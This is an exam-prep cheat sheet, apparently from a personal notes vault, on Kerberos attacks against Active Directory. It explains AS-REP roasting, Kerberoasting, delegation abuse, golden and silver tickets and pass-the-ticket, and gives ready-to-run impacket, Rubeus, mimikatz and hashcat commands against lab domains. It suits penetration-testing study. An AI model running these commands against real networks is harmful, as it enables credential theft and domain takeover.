---
tags: [ad]
---
# Kerberos Attacks

> The crown jewels of AD offense: extract crackable hashes (AS-REP, Kerberoast) and forge tickets. These are
> almost always part of the exam AD chain.
> Related: [[AD MOC]] · [[AD Enumeration]] · [[88 - Kerberos]] · [[Password Attacks MOC]] · [[Credential Access and Movement]]

## 30-second Kerberos primer (so the attacks make sense)
1. Client proves identity to the DC (**AS-REQ**, encrypting a timestamp with its password hash) → gets a
   **TGT** (**AS-REP**).
2. Client presents the TGT to ask for a service ticket (**TGS-REQ**) → gets a **TGS** encrypted with the
   *service account's* password hash.
Two facts create the attacks: (a) if **pre-auth is disabled**, anyone can request an AS-REP and crack it
(AS-REP roast); (b) any user can request a **TGS for any SPN**, and it's encrypted with the service account's
password → crack it offline (Kerberoast).

## AS-REP Roasting (no creds needed, just usernames)
Targets accounts with **"Do not require Kerberos pre-authentication."** The DC returns an AS-REP encrypted with
the user's password hash → crack it offline.
```bash
# With a user list, unauthenticated:
impacket-GetNPUsers corp.htb/ -no-pass -usersfile users.txt -dc-ip <dc> -format hashcat -outputfile asrep.txt
# With a valid cred (finds all no-preauth users):
impacket-GetNPUsers corp.htb/user:pass -request -dc-ip <dc>
# Windows: Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt        # crack
```

## Kerberoasting (needs any valid domain cred)
Targets accounts with an **SPN** (service accounts — often high-priv, often weak passwords). Request their TGS,
crack the service account's password offline. **No special privileges required.**
```bash
impacket-GetUserSPNs corp.htb/user:pass -dc-ip <dc> -request -outputfile kerb.txt
# Windows: Rubeus.exe kerberoast /outfile:kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt         # crack (RC4); -m 19700 for AES
```
Cracked service-account password → often local admin somewhere, sometimes DA. Then move laterally.
→ [[Credential Access and Movement]]

## Delegation abuses (situational but powerful)
- **Unconstrained delegation** — a host configured for it caches TGTs of anyone who connects; coerce a DC to
  authenticate to it (PrinterBug/PetitPotam) → capture the DC's TGT → DCSync.
- **Constrained delegation (S4U)** — an account allowed to delegate to a service can impersonate *any* user to
  that service. `impacket-getST -spn <svc> -impersonate Administrator ...`.
- **Resource-Based Constrained Delegation (RBCD)** — if you can write `msDS-AllowedToActOnBehalfOfOtherIdentity`
  on a computer (via an ACL edge), add a controlled machine account and impersonate admin to that host.
  BloodHound flags these edges. → [[AD PrivEsc and Domain Dominance]]

## Ticket forgery (post-compromise persistence)
- **Golden ticket** — with the **krbtgt** hash (from DCSync/NTDS) you forge TGTs for *any* user, including DA,
  valid until krbtgt changes twice. Total domain persistence.
  ```
  mimikatz: kerberos::golden /user:Administrator /domain:corp.htb /sid:<domsid> /krbtgt:<hash> /ptt
  ```
- **Silver ticket** — with a *service account's* hash, forge a TGS for that one service (stealthier, no DC contact).

## Pass-the-ticket (PtT)
Use a stolen/forged ticket without the password:
```bash
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass corp.htb/Administrator@target
# Windows: Rubeus.exe ptt /ticket:<b64>
```

## Overpass-the-hash (hash → ticket)
Turn an NT hash into a Kerberos TGT (to use Kerberos-only services):
```bash
impacket-getTGT corp.htb/user -hashes :<NThash>
```

## Pitfalls  #rabbit-hole
- **Clock skew** — Kerberos fails with `KRB_AP_ERR_SKEW` if your clock differs from the DC by >5 min. Sync:
  `sudo ntpdate <dc>` or `sudo rdate -n <dc>`. Do this before every Kerberos attack.
- Wrong hashcat mode (18200 AS-REP vs 13100 Kerberoast RC4 vs 19700 AES) → won't crack.
- Kerberoasting returns AES-only tickets (harder to crack) — note the mode; try to find RC4-enabled accounts.
- Roasting a strong-password service account → uncrackable; move to another edge, don't grind.
